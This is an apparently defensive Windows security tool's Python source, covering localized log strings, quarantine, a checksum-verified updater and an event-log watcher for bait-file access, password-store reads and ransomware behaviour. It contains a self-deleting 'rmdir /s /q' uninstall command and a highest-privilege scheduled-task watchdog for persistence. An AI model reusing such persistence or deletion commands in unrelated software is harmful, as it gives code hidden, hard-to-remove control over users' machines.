     "Finestra non nascosta: ", "Venster niet verborgen: ", "Janela não ocultada: ", "Nie ukryto okna: ",
     "Pencere gizlenemedi: ", "Окно не скрыто: "),
    ("Fenster nicht gezeigt: ", "Window not shown: ", "Ventana no mostrada: ", "Fenêtre non affichée : ",
     "Finestra non mostrata: ", "Venster niet getoond: ", "Janela não exibida: ", "Nie pokazano okna: ",
     "Pencere gösterilemedi: ", "Окно не показано: "),
    ("Fenster nicht enttarnt: ", "Window not uncloaked: ", "Ventana no desocultada: ", "Fenêtre non démasquée : ",
     "Finestra non resa visibile: ", "Venster niet zichtbaar gemaakt: ", "Janela não reexibida: ", "Nie odkryto okna: ",
     "Pencere görünür yapılamadı: ", "Окно не раскрыто: "),
    ("Fensterrahmen nicht angepasst: ", "Window frame not adjusted: ", "Marco de la ventana no ajustado: ",
     "Cadre de la fenêtre non ajusté : ", "Cornice della finestra non adattata: ", "Vensterrand niet aangepast: ",
     "Moldura da janela não ajustada: ", "Nie dopasowano ramki okna: ", "Pencere çerçevesi ayarlanamadı: ",
     "Рамка окна не настроена: "),
    ("WebView-Sichtbarkeit setzen fehlgeschlagen: ", "Setting WebView visibility failed: ",
     "Error al cambiar la visibilidad de WebView: ", "Échec du réglage de la visibilité WebView : ",
     "Impostazione della visibilità di WebView non riuscita: ", "WebView-zichtbaarheid instellen mislukt: ",
     "Falha ao definir a visibilidade do WebView: ", "Nie udało się ustawić widoczności WebView: ",
     "WebView görünürlüğü ayarlanamadı: ", "Не удалось задать видимость WebView: "),
    ("Aufwaermen des Fensters fehlgeschlagen: ", "Window warm-up failed: ", "Error al preparar la ventana: ",
     "Échec de la préparation de la fenêtre : ", "Preparazione della finestra non riuscita: ", "Venster voorbereiden mislukt: ",
     "Falha ao preparar a janela: ", "Przygotowanie okna nie powiodło się: ", "Pencere hazırlanamadı: ",
     "Не удалось подготовить окно: "),
    # ---- update
    ("Update-Datei nicht gefunden:", "Update file not found:", "Archivo de actualización no encontrado:",
     "Fichier de mise à jour introuvable :", "File di aggiornamento non trovato:", "Updatebestand niet gevonden:",
     "Arquivo de atualização não encontrado:", "Nie znaleziono pliku aktualizacji:", "Güncelleme dosyası bulunamadı:",
     "Файл обновления не найден:"),
    ("Checksum mismatch - update cancelled", "checksum mismatch - update cancelled",
     "la suma de comprobación no coincide - actualización cancelada", "somme de contrôle incorrecte - mise à jour annulée",
     "checksum non corrispondente - aggiornamento annullato", "controlesom komt niet overeen - update geannuleerd",
     "soma de verificação não confere - atualização cancelada", "niezgodna suma kontrolna - aktualizację przerwano",
     "sağlama toplamı uyuşmuyor - güncelleme iptal edildi", "контрольная сумма не совпадает - обновление отменено"),
    ("unsicherer Pfad im ZIP: ", "unsafe path in ZIP: ", "ruta insegura en el ZIP: ", "chemin non sûr dans le ZIP : ",
     "percorso non sicuro nello ZIP: ", "onveilig pad in ZIP: ", "caminho inseguro no ZIP: ", "niebezpieczna ścieżka w ZIP: ",
     "ZIP içinde güvensiz yol: ", "небезопасный путь в ZIP: "),
    ("BaitGuard.exe missing in the update", "BaitGuard.exe missing in update", "falta BaitGuard.exe en la actualización",
     "BaitGuard.exe absent de la mise à jour", "BaitGuard.exe mancante nell'aggiornamento", "BaitGuard.exe ontbreekt in de update",
     "BaitGuard.exe ausente na atualização", "brak BaitGuard.exe w aktualizacji", "güncellemede BaitGuard.exe eksik",
     "в обновлении нет BaitGuard.exe"),
    ("Update fehlgeschlagen - Details im Protokoll", "Update failed - details in the log",
     "Error en la actualización - detalles en el registro", "Échec de la mise à jour - détails dans le journal",
     "Aggiornamento non riuscito - dettagli nel registro", "Bijwerken mislukt - details in het logboek",
     "Falha na atualização - detalhes no log", "Aktualizacja nie powiodła się - szczegóły w dzienniku",
     "Güncelleme başarısız - ayrıntılar günlükte", "Не удалось обновить - подробности в журнале"),
    ("Update fehlgeschlagen: ", "Update failed: ", "Error en la actualización: ", "Échec de la mise à jour : ",
     "Aggiornamento non riuscito: ", "Bijwerken mislukt: ", "Falha na atualização: ", "Aktualizacja nie powiodła się: ",
     "Güncelleme başarısız: ", "Не удалось обновить: "),
    ("Update-Pruefung fehlgeschlagen: ", "Update check failed: ", "Error al buscar actualizaciones: ",
     "Échec de la recherche de mises à jour : ", "Controllo aggiornamenti non riuscito: ", "Controle op updates mislukt: ",
     "Falha ao procurar atualizações: ", "Sprawdzanie aktualizacji nie powiodło się: ", "Güncelleme denetimi başarısız: ",
     "Ошибка проверки обновлений: "),
    ("Update-Fenster laedt nicht - Update laeuft trotzdem weiter", "Update window does not load - update continues anyway",
     "La ventana de actualización no carga - la actualización continúa igualmente",
     "La fenêtre de mise à jour ne se charge pas - la mise à jour continue quand même",
     "La finestra di aggiornamento non si carica - l'aggiornamento continua comunque",
     "Updatevenster laadt niet - update gaat toch door",
     "A janela de atualização não carrega - a atualização continua mesmo assim",
     "Okno aktualizacji się nie ładuje - aktualizacja trwa mimo to",
     "Güncelleme penceresi yüklenmiyor - güncelleme yine de sürüyor",
     "Окно обновления не загружается - обновление всё равно продолжается"),
    ("Update-Fenster nicht nach vorn: ", "Update window not brought to front: ",
     "Ventana de actualización no traída al frente: ", "Fenêtre de mise à jour non mise au premier plan : ",
     "Finestra di aggiornamento non portata in primo piano: ", "Updatevenster niet naar voren gehaald: ",
     "Janela de atualização não trazida para a frente: ", "Nie przeniesiono okna aktualizacji na wierzch: ",
     "Güncelleme penceresi öne getirilemedi: ", "Окно обновления не выведено на передний план: "),
    ("Update-Fenster: ", "Update window: ", "Ventana de actualización: ", "Fenêtre de mise à jour : ",
     "Finestra di aggiornamento: ", "Updatevenster: ", "Janela de atualização: ", "Okno aktualizacji: ",
     "Güncelleme penceresi: ", "Окно обновления: "),
    ("Update gestartet (public) aus {0}", "Update started (download) from {0}", "Actualización iniciada (descarga) desde {0}",
     "Mise à jour lancée (téléchargement) depuis {0}", "Aggiornamento avviato (download) da {0}",
     "Update gestart (download) vanuit {0}", "Atualização iniciada (download) a partir de {0}",
     "Rozpoczęto aktualizację (pobrana) z {0}", "Güncelleme başlatıldı (indirilen), kaynak: {0}",
     "Обновление запущено (загруженное) из {0}"),
    ("Update gestartet (local) aus {0}", "Update started (local build) from {0}",
     "Actualización iniciada (compilación local) desde {0}", "Mise à jour lancée (version locale) depuis {0}",
     "Aggiornamento avviato (build locale) da {0}", "Update gestart (lokale build) vanuit {0}",
     "Atualização iniciada (build local) a partir de {0}", "Rozpoczęto aktualizację (lokalna kompilacja) z {0}",
     "Güncelleme başlatıldı (yerel derleme), kaynak: {0}", "Обновление запущено (локальная сборка) из {0}"),
    ("Update gestartet (lokales Skript, Windows fragt nach Admin-Rechten)",
     "Update started (local script, Windows asks for admin rights)",
     "Actualización iniciada (script local, Windows pide derechos de administrador)",
     "Mise à jour lancée (script local, Windows demande les droits administrateur)",
     "Aggiornamento avviato (script locale, Windows chiede i diritti di amministratore)",
     "Update gestart (lokaal script, Windows vraagt om beheerdersrechten)",
     "Atualização iniciada (script local, o Windows pede direitos de administrador)",
     "Rozpoczęto aktualizację (lokalny skrypt, Windows prosi o uprawnienia administratora)",
     "Güncelleme başlatıldı (yerel betik, Windows yönetici hakları istiyor)",
     "Обновление запущено (локальный сценарий, Windows запрашивает права администратора)"),
    ("Update auf {0} gestartet", "Update to {0} started", "Actualización a {0} iniciada", "Mise à jour vers {0} lancée",
     "Aggiornamento a {0} avviato", "Update naar {0} gestart", "Atualização para {0} iniciada",
     "Rozpoczęto aktualizację do {0}", "{0} sürümüne güncelleme başlatıldı", "Запущено обновление до {0}"),
    ("Update vom Nutzer gestoppt - alte Version wird wieder gestartet",
     "Update stopped by the user - old version is started again",
     "Actualización detenida por el usuario - se vuelve a iniciar la versión anterior",
     "Mise à jour arrêtée par l'utilisateur - l'ancienne version redémarre",
     "Aggiornamento interrotto dall'utente - viene riavviata la versione precedente",
     "Update door de gebruiker gestopt - oude versie wordt weer gestart",
     "Atualização interrompida pelo usuário - a versão antiga é iniciada novamente",
     "Aktualizacja zatrzymana przez użytkownika - stara wersja jest uruchamiana ponownie",
     "Güncelleme kullanıcı tarafından durduruldu - eski sürüm yeniden başlatılıyor",
     "Обновление остановлено пользователем - снова запускается старая версия"),
    ("Update abgebrochen: Windows-Abfrage abgelehnt oder Updater nicht gestartet",
     "Update cancelled: Windows prompt declined or updater not started",
     "Actualización cancelada: se rechazó el aviso de Windows o el actualizador no se inició",
     "Mise à jour annulée : invite Windows refusée ou programme de mise à jour non lancé",
     "Aggiornamento annullato: richiesta di Windows rifiutata o programma di aggiornamento non avviato",
     "Update geannuleerd: Windows-vraag geweigerd of updateprogramma niet gestart",
     "Atualização cancelada: aviso do Windows recusado ou atualizador não iniciado",
     "Aktualizacja przerwana: odrzucono monit Windows lub nie uruchomiono aktualizatora",
     "Güncelleme iptal edildi: Windows istemi reddedildi veya güncelleyici başlatılmadı",
     "Обновление отменено: запрос Windows отклонён или программа обновления не запущена"),
    ("Update: ", "Update: ", "Actualización: ", "Mise à jour : ", "Aggiornamento: ", "Update: ", "Atualização: ",
     "Aktualizacja: ", "Güncelleme: ", "Обновление: "),
    # last resort for "<function> fehlgeschlagen: <error>" lines (function names are technical identifiers)
    (" fehlgeschlagen: ", " failed: ", " falló: ", " a échoué : ", " non riuscito: ", " mislukt: ", " falhou: ",
     " nie powiodło się: ", " başarısız: ", " - ошибка: "),
]
EN += [(r[0], r[1]) for r in MORE_TEXT]
MORE_I18N = {lang: {r[0]: r[i + 1] for r in MORE_TEXT} for i, lang in enumerate(MORE_LANGS)}


_TR_TABLES = {}


def _tr_table(lang):
    """One regex over all German texts (longest first): a single pass, so a translation is never translated again.
    {0}, {1} in a text match variable parts. A word-like text matches only as a whole word and never as a path
    segment (C:\\...\\Autostart\\x.lnk stays). Grouped by first character: the regex engine then skips all other
    positions quickly (events.log can have many thousand lines)."""
    if lang not in _TR_TABLES:
        own = {**dict(EN), **EVENT_TEXT.get(lang, {}), **ACCESS_I18N.get(lang, {}), **MORE_I18N.get(lang, {})}
        keys = sorted(own, key=lambda k: -len(re.sub(r"\{\d\}", "", k)))
        groups = {}
        for i, k in enumerate(keys):
            parts = re.split(r"\{(\d)\}", k[1:])
            rx = "".join(re.escape(p) if j % 2 == 0 else
                         (f"(?P<k{i}_{p}>[^\\n]*)" if j == len(parts) - 2 and not parts[-1] else f"(?P<k{i}_{p}>[^\\n]*?)")
                         for j, p in enumerate(parts))
            first = re.escape(k[0])
            if k[0].isalpha():
                rx = f"(?<!(?:[^\\W\\d_]|\\\\){first})" + rx
            if k[-1].isalpha():
                rx += r"(?![^\W\d_]|\\)"
            groups.setdefault(first, []).append(f"(?P<k{i}>{rx})")
        _TR_TABLES[lang] = (re.compile("|".join(f"{c}(?:{'|'.join(a)})" for c, a in groups.items())), keys, own)
    return _TR_TABLES[lang]


def translate(text, lang):
    """Output a German event text in lang. Variable parts ({0}) are translated too (they may hold more event text)."""
    if lang == "de" or not text:
        return text
    rx, keys, own = _tr_table(lang)

    def sub(m):
        i = int(m.lastgroup[1:])
        return re.sub(r"\{(\d)\}", lambda p: translate(m.group(f"k{i}_{p.group(1)}"), lang), own[keys[i]])
    return rx.sub(sub, text)


def to_en(text):
    """Translate known German event texts; unknown ones stay German."""
    return translate(text, "en")


def file_sha256(path):
    st = os.stat(path)
    key = (os.path.normcase(path), st.st_size, st.st_mtime_ns)
    if key not in _HASHES:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
        if len(_HASHES) > 500:
            _HASHES.clear()
        _HASHES[key] = h.hexdigest()
    return _HASHES[key]


def is_allowed(path, allowed=None):
    """Always allowed by the user? Applies only to exactly this file: replaced/updated -> warning again."""
    allowed = load_json(ALLOWED, []) if allowed is None else allowed
    if not path or not isinstance(allowed, list):
        return False
    norm = os.path.normcase(path)
    hashes = {a.get("sha256") for a in allowed if isinstance(a, dict) and os.path.normcase(str(a.get("path", ""))) == norm}
    if not hashes:
        return False
    try:
        return file_sha256(path) in hashes
    except OSError:
        return False


def allow_program(path):
    allowed = [a for a in load_json(ALLOWED, []) if isinstance(a, dict)
               and os.path.normcase(str(a.get("path", ""))) != os.path.normcase(path)]
    allowed.append({"path": path, "sha256": file_sha256(path)})
    save_json(ALLOWED, allowed)


def unallow_program(path):
    save_json(ALLOWED, [a for a in load_json(ALLOWED, []) if isinstance(a, dict) and a.get("path") != path])


def quarantine_ok(path):
    """Only programs from user folders: never Windows, Program Files or script programs (your Python!)."""
    p = (path or "").lower()
    return (bool(p) and os.path.isfile(path) and not in_system_dir(p) and not p.startswith(ADMIN_PREFIXES)
            and os.path.basename(p) not in SCRIPT_HOSTS and p != OWN_EXE)


@contextlib.contextmanager
def pinned(path, is_dir=False):
    """Opens file/folder and keeps the handle open: meanwhile nobody can rename a parent folder or
    swap it for a junction (Windows refuses). Returns the real location (junctions resolved) for checking.
    Without this, malware could redirect the folder between check and move and make BaitGuard (admin) e.g.
    move its own BaitGuard.exe in Program Files "into quarantine"."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateFileW.restype = ctypes.c_void_p
    k32.CreateFileW.argtypes = [ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p,
                                ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p]
    k32.GetFinalPathNameByHandleW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong]
    k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # read attributes + SYNCHRONIZE; all share modes (also delete: our own move); do not follow reparse point
    h = k32.CreateFileW(path, 0x80 | 0x00100000, 7, None, 3, 0x00200000 | (0x02000000 if is_dir else 0), None)
    if h is None or h == ctypes.c_void_p(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        buf = ctypes.create_unicode_buffer(32768)
        n = k32.GetFinalPathNameByHandleW(h, buf, 32768, 0)
        real = buf.value[:n] if 0 < n < 32768 else ""
        if real.startswith("\\\\?\\UNC\\"):
            real = "\\\\" + real[8:]
        elif real.startswith("\\\\?\\"):
            real = real[4:]
        yield real
    finally:
        k32.CloseHandle(h)


def same_path(a, b):
    return bool(a) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))


def quarantine_file(path):
    """Move a killed program into the locked folder. Returns: new path or None."""
    if not SETTINGS["quarantine"] or not quarantine_ok(path):
        return None
    os.makedirs(QUARANTINE_DIR, exist_ok=True)
    for _ in range(10):  # the killed process releases the file only after a moment
        try:
            with pinned(path) as real:
                if not same_path(real, path) or is_reparse(real) or not quarantine_ok(real):
                    log(f"Quarantaene abgelehnt: {path} liegt in Wirklichkeit unter {real} (Junction?)")
                    return None
                digest = file_sha256(real)
                dest = os.path.join(QUARANTINE_DIR, digest + ".quarantine")
                shutil.move(real, dest)
            break
        except OSError:
            time.sleep(0.5)
    else:
        return None
    items = [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != digest]
    items.append({"id": digest, "path": path, "time": datetime.datetime.now().isoformat(timespec="seconds")})
    save_json(QUARANTINE, items)
    log(f"In Quarantaene: {path}")
    return dest


def _quarantine_item(qid):
    if not isinstance(qid, str) or not re.fullmatch(r"[0-9a-f]{64}", qid):
        return None
    return next((q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") == qid), None)


def restore_file(qid):
    item = _quarantine_item(qid)
    if not item:
        return "nicht gefunden"
    dst = item["path"]
    d = os.path.dirname(dst)
    while d and os.path.dirname(d) != d:  # a junction could redirect the write-back to C:\Windows
        if is_reparse(d):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        d = os.path.dirname(d)
    if os.path.exists(dst):
        return "Am Originalort liegt schon eine Datei"
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    with pinned(os.path.dirname(dst), True) as real:  # pin the target folder: no redirect between check and write
        if not same_path(real, os.path.dirname(dst)):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        if os.path.exists(dst):
            return "Am Originalort liegt schon eine Datei"
        shutil.move(os.path.join(QUARANTINE_DIR, qid + ".quarantine"), dst)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene wiederhergestellt: {dst}")
    return ""


def delete_quarantined(qid):
    if not _quarantine_item(qid):
        return "nicht gefunden"
    f = os.path.join(QUARANTINE_DIR, qid + ".quarantine")
    if os.path.exists(f):
        os.remove(f)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene geloescht: {qid}")
    return ""


def latest_release():
    """(tag, ZIP URL, SHA256 URL) of the newest GitHub release."""
    import urllib.request
    req = urllib.request.Request(f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest",
                                 headers={"User-Agent": "BaitGuard", "Accept": "application/vnd.github+json"})
    with urllib.request.urlopen(req, timeout=15) as r:
        data = json.load(r)
    prefix = f"https://github.com/{GITHUB_REPO}/releases/download/"
    urls = {a.get("name", ""): a.get("browser_download_url", "") for a in data.get("assets", [])}
    zip_name = next((n for n in urls if n.endswith("-windows.zip") and urls[n].startswith(prefix)), None)
    sha = urls.get(f"{zip_name}.sha256", "") if zip_name else ""
    return data.get("tag_name", ""), urls.get(zip_name), sha if sha.startswith(prefix) else None


def install_update(zip_url, sha_url):
    """Download ZIP, compare checksum, extract, helper script replaces Program Files and restarts."""
    import urllib.request, zipfile
    work = os.path.join(APP_DIR, "update")
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)
    z = os.path.join(work, "new.zip")
    urllib.request.urlretrieve(zip_url, z)
    with urllib.request.urlopen(sha_url, timeout=15) as r:
        want = r.read().decode().split()[0].lower()
    if file_sha256(z) != want:
        raise ValueError("Checksum mismatch - update cancelled")
    with zipfile.ZipFile(z) as f:
        for name in f.namelist():  # no paths outside the update folder (../)
            if name.startswith(("/", "\\")) or ".." in name.replace("\\", "/").split("/"):
                raise ValueError(f"unsicherer Pfad im ZIP: {name}")
        f.extractall(work)
    new = os.path.join(work, "BaitGuard")
    if not os.path.isfile(os.path.join(new, "BaitGuard.exe")):
        raise ValueError("BaitGuard.exe missing in the update")
    # The new version replaces itself (own window, no CMD). It runs from the admin-protected
    # update folder and inherits admin rights; run_updater() checks the folder once more.
    exe = os.path.join(new, "BaitGuard.exe")
    flags = subprocess.CREATE_NEW_PROCESS_GROUP
    try:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags | 0x01000000)  # BREAKAWAY_FROM_JOB
    except OSError:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags)


def load_settings(data=None):
    """settings.json -> SETTINGS. Unknown keys or wrong values: keep the default."""
    data = load_json(SETTINGS_FILE, {}) if data is None else data
    SETTINGS.clear()
    SETTINGS.update(DEFAULT_SETTINGS)
    if isinstance(data, dict):
        SETTINGS.update({k: v for k, v in data.items()
                         if k in DEFAULT_SETTINGS and type(v) is type(DEFAULT_SETTINGS[k])})
    if SETTINGS["reaction"] not in REACTIONS:
        SETTINGS["reaction"] = "freeze"
    if SETTINGS["full_scan_days"] not in SCAN_DAYS:
        SETTINGS["full_scan_days"] = 30
    if SETTINGS["language"] not in LANGS:
        SETTINGS["language"] = "auto"


def uninstall_baits():
    STOPPING.set()
    with GUARD_LOCK:  # let a running self-check finish first (it would place baits again)
        try:
            set_autostart(False)
        except Exception as e:
            log(f"Autostart entfernen fehlgeschlagen: {e}")
        enable_security_privilege()
        for s in load_state():
            try:
                remove_bait(s["path"], s.get("root"))
            except OSError as e:
                log(f"Konnte {s['path']} nicht entfernen: {e}")
        for path in load_json(STORES, []):
            try:
                unaudit_store(path)
            except Exception as e:
                log(f"Ueberwachung von {path} nicht entfernt: {e!r}")
        unblock_internet()  # do not leave firewall blocks orphaned
        try:
            set_audit(False)
        except Exception as e:
            log(f"auditpol zuruecksetzen fehlgeschlagen: {e}")
        shutil.rmtree(APP_DIR, ignore_errors=True)
    if getattr(sys, "frozen", False):  # a running .exe cannot delete itself: shortly afterwards
        subprocess.Popen(f'"{sysexe("cmd.exe")}" /d /c ping -n 4 127.0.0.1 >nul & rmdir /s /q "{PROGRAM_DIR}"',
                         creationflags=subprocess.CREATE_NO_WINDOW)


def set_autostart(enable):
    """Scheduled task: start with admin rights at every logon, without UAC prompt.
    Second trigger every minute = watchdog: if BaitGuard is killed, it runs again shortly after."""
    if enable:
        if getattr(sys, "frozen", False):
            action = f"New-ScheduledTaskAction -Execute '{os.path.join(PROGRAM_DIR, 'BaitGuard.exe')}'"
        else:  # development mode: script directly (less secure, files live in the user folder)
            pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            action = (f"New-ScheduledTaskAction -Execute '{pythonw}' "
                      f"-Argument '\"{os.path.abspath(__file__)}\"'")
        import win32api
        user = win32api.GetUserNameEx(2).replace("'", "''")  # from the logon token, not from %USERNAME% (HKCU)
        ps = (f"$a={action};"
              f"$u='{user}';"
              "$t1=New-ScheduledTaskTrigger -AtLogOn -User $u;"
              "$t2=New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1);"
              "$p=New-ScheduledTaskPrincipal -UserId $u -RunLevel Highest -LogonType Interactive;"
              # without these settings Windows ends the task after 72 h or on battery
              "$s=New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0 -AllowStartIfOnBatteries "
              "-DontStopIfGoingOnBatteries -MultipleInstances IgnoreNew -RestartCount 999 "
              "-RestartInterval (New-TimeSpan -Minutes 1);"
              "Register-ScheduledTask -TaskName BaitGuard -Action $a -Trigger @($t1,$t2) -Principal $p "
              "-Settings $s -Force | Out-Null")
    else:
        ps = "Unregister-ScheduledTask -TaskName BaitGuard -Confirm:$false -ErrorAction SilentlyContinue"
    # Time limit: if WMI hangs (task scheduler runs through it), startup must not block forever
    powershell(ps, ("Microsoft.PowerShell.Utility", "ScheduledTasks"), check=True, capture_output=True,
               creationflags=subprocess.CREATE_NO_WINDOW, timeout=60)


def utc_stamp(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


SEEN_LOCK = threading.Lock()
SEEN_MAX = [None]


def mark_seen(dt):
    """Everything up to here is reported: replay none of it at the next start."""
    with SEEN_LOCK:
        if SEEN_MAX[0] is not None and dt <= SEEN_MAX[0]:
            return
        SEEN_MAX[0] = dt
        with open(LAST_SEEN, "w") as f:
            f.write(dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ"))


class Watcher:
    """Subscribes to security events live and freezes anyone who touches a bait."""
    # 4656 = access requested (also DENIED), 4663 = access done, 4719 = audit changed, 1102 = log cleared
    IDS = "EventID=4656 or EventID=4663 or EventID=4719 or EventID=1102"
    QUERY = f"*[System[({IDS})]]"
    # Sysmon (optional): 1 = process start (ClickFix), 9 = raw disk read, 10 = access to the
    # BaitGuard process, 20 = WMI autostart, 22 = DNS query (Telegram/Discord/upload sites),
    # 11/26 = file created/deleted in Documents & co. (ransomware behavior)
    SYSMON_IDS = "EventID=1 or EventID=9 or EventID=10 or EventID=11 or EventID=20 or EventID=22 or EventID=26"
    SYSMON_QUERY = f"*[System[({SYSMON_IDS})]]"
    # Defender: 1116 malware found, 5001 real-time protection off, 5007 setting/exclusion changed,
    # 5010/5012 scan off, 5013 tamper protection blocked a disable attempt, 1015 suspicious
    # behavior, 1117 removed, 1118/1119 removal failed, 1121 attack surface rule blocked
    DEFENDER_IDS = ("EventID=1116 or EventID=5001 or EventID=5007 or EventID=5010 or EventID=5012 or EventID=5013"
                    " or EventID=1015 or EventID=1117 or EventID=1118 or EventID=1119 or EventID=1121")

    def __init__(self, out_queue):
        self.q = out_queue
        self.own_pid = os.getpid()
        self.seen = {}
        self.replay_after = None  # replay: everything up to here was already reported live
        self.planned_stop = False  # last stop was planned (setup/update/user): do not replay its process access
        self.paths, self.ids = set(), set()
        self.sub = self.sysmon_sub = self.defender_sub = self.ps_sub = None
        self.sysmon_alive = True
        self.broken = False
        self.raw_logged = set()  # programs whose raw disk access is already logged
        self.counts, self.counts_t = {}, time.time()  # events per type: shows in the log what costs CPU
        self.stores = []  # [(path_lower, name)] real password stores with read auditing
        self.once = {}  # key -> time: report only once (per PID, path, domain ...)
        self.ps_parts = {}  # ScriptBlockId -> {part number: text}: long scripts come in parts
        self.ransom = {}  # pid -> times of suspicious file changes

    def update(self, state):
        paths = {s["path"].lower() for s in state} | {s["root"].lower() for s in state if s.get("root")}
        ids = {tuple(i) for s in state for i in s.get("ids", [])}
        self.paths, self.ids = paths, ids  # assign new objects: the callback thread reads in parallel

    def is_bait(self, object_name):
        if not object_name:
            return False
        if object_name.lower() in self.paths:
            return True
        return file_ident(object_name) in self.ids  # moved, hardlink, shadow copy

    def start(self):
        import win32evtlog
        self.sub = win32evtlog.EvtSubscribe("Security", win32evtlog.EvtSubscribeToFutureEvents,
                                            Query=self.QUERY, Callback=self._on_event)
        try:
            self.sysmon_sub = win32evtlog.EvtSubscribe(SYSMON_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                       Query=self.SYSMON_QUERY, Callback=self._on_event)
        except Exception:
            self.sysmon_sub = None  # Sysmon not installed
        try:
            self.defender_sub = win32evtlog.EvtSubscribe(DEFENDER_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                         Query=f"*[System[({self.DEFENDER_IDS})]]",
                                                         Callback=self._on_event)
        except Exception:
            self.defender_sub = None  # other antivirus instead of Defender
        try:
            self.ps_sub = win32evtlog.EvtSubscribe(PS_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                   Query="*[System[(EventID=4104)]]", Callback=self._on_event)
        except Exception:
            self.ps_sub = None

    def replay_since(self, since):
        """Replay accesses that happened while BaitGuard was not running."""
        import win32evtlog
        self.replay_after = since
        when = f"TimeCreated[@SystemTime>='{utc_stamp(since)}']"
        for channel, ids in (("Security", self.IDS), (SYSMON_CHANNEL, self.SYSMON_IDS),
                             (DEFENDER_CHANNEL, self.DEFENDER_IDS), (PS_CHANNEL, "EventID=4104")):
            try:
                h = win32evtlog.EvtQuery(channel, win32evtlog.EvtQueryChannelPath, f"*[System[({ids}) and {when}]]")
            except Exception:
                continue
            while True:
                batch = win32evtlog.EvtNext(h, 50)
                if not batch:
                    break
                for evt in batch:
                    try:
                        self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=False)
                    except Exception as e:  # a broken event must not abort the replay
                        log(f"Fehler beim Nachmelden: {e!r}")

    def _on_event(self, action, _ctx, evt):
        import win32evtlog
        if action == win32evtlog.EvtSubscribeActionError:
            self.broken = True  # guard_loop subscribes again
            return
        if action != win32evtlog.EvtSubscribeActionDeliver:
            return
        try:
            self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=True)
        except Exception as e:  # callback must never die, otherwise monitoring ends
            log(f"Fehler im Ereignis-Handler: {e!r}")

    def _process(self, xml_text, live):
        ev = parse_event(xml_text)
        k = f'{ev["provider"].split("-")[-1]} {ev["id"]}'
        self.counts[k] = self.counts.get(k, 0) + 1
        if time.time() - self.counts_t > 600:
            top = sorted(self.counts.items(), key=lambda x: -x[1])[:6]
            log("Ereignisse (10 min): " + ", ".join(f"{n} x {k}" for k, n in top))
            self.counts, self.counts_t = {}, time.time()
        if not live and self.replay_after and ev["time"] and ev["time"] <= self.replay_after:
            return  # already reported live (query rounds down to whole seconds)
        if ev["provider"] == DEFENDER_PROVIDER:
            problem = defender_problem(ev)
            # 1121 often reports the same blocked file every second
            if problem and (ev["id"] != 1121 or self._once(("1121", ev["data"].get("Path", "").lower()), 3600)):
                self.report("Windows Defender", problem, alarm=ev["id"] not in (1117, 1121))
            return
        if ev["provider"] == "Microsoft-Windows-PowerShell":
            if ev["id"] == 4104 and SETTINGS["guard_powershell"]:
                self._ps_block(ev, xml_text, live)
            return
        if ev["id"] == 4719 and FILE_SYSTEM_AUDIT.lower() in xml_text.lower():
            if own_audit_change(ev["time"]):
                return  # BaitGuard turned on auditing itself
            self.report("Windows-Dateiueberwachung", "wurde geaendert (evtl. abgeschaltet)")
            return
        if ev["id"] == 1102:
            self.report("Windows-Sicherheitsprotokoll", "wurde geloescht - jemand verwischt Spuren")
            return
        if ev["provider"] == "Microsoft-Windows-Sysmon":
            self._sysmon(ev, live)
            return
        if ev["id"] in (4656, 4663):
            store = store_hit(ev["object"], self.stores)
            if store:  # before is_bait: browsers read constantly, file_ident per event would be expensive
                if ev["id"] == 4663 and SETTINGS["guard_stores"]:
                    self._store_read(ev, store, live)
                return
        if ev["id"] not in (4656, 4663) or not self.is_bait(ev["object"]):
            return
        what = access_text(ev["mask"], ev["failed"])
        self._act(ev, what, live)

    def _sysmon(self, ev, live):
        proc = ev["process"].lower()
        # Installed programs (Program Files, only admins write there) read SMART data raw (L-Connect,
        # HWiNFO) or hook into all processes (Windhawk). Bait accesses are still frozen.
        # Otherwise only signed ones: some installers leave subfolders writable for all. Event 10 (access to
        # BaitGuard) stays allowed: without admin rights nobody gets access there anyway, overlays/injectors do.
        if ev["id"] != 1 and proc.startswith(ADMIN_PREFIXES) and (ev["id"] == 10 or proc.startswith(WIN_PREFIX) or is_signed(ev["process"])):
            return  # check process start anyway: pwsh.exe lives in Program Files
        if ev["id"] in (11, 26):
            self._ransom(ev, live)
            return
        if ev["id"] == 9:
            # Only log raw access, never freeze: Windows (SearchHost, WmiPrvSE) and game anti-cheat
            # (Roblox, EasyAntiCheat) do this constantly. Password thieves read files normally -> baits catch them.
            if live and proc not in self.raw_logged:
                self.raw_logged.add(proc)
                log(f"Info: {ev['process']} liest die Festplatte roh ({ev['data'].get('Device')})")
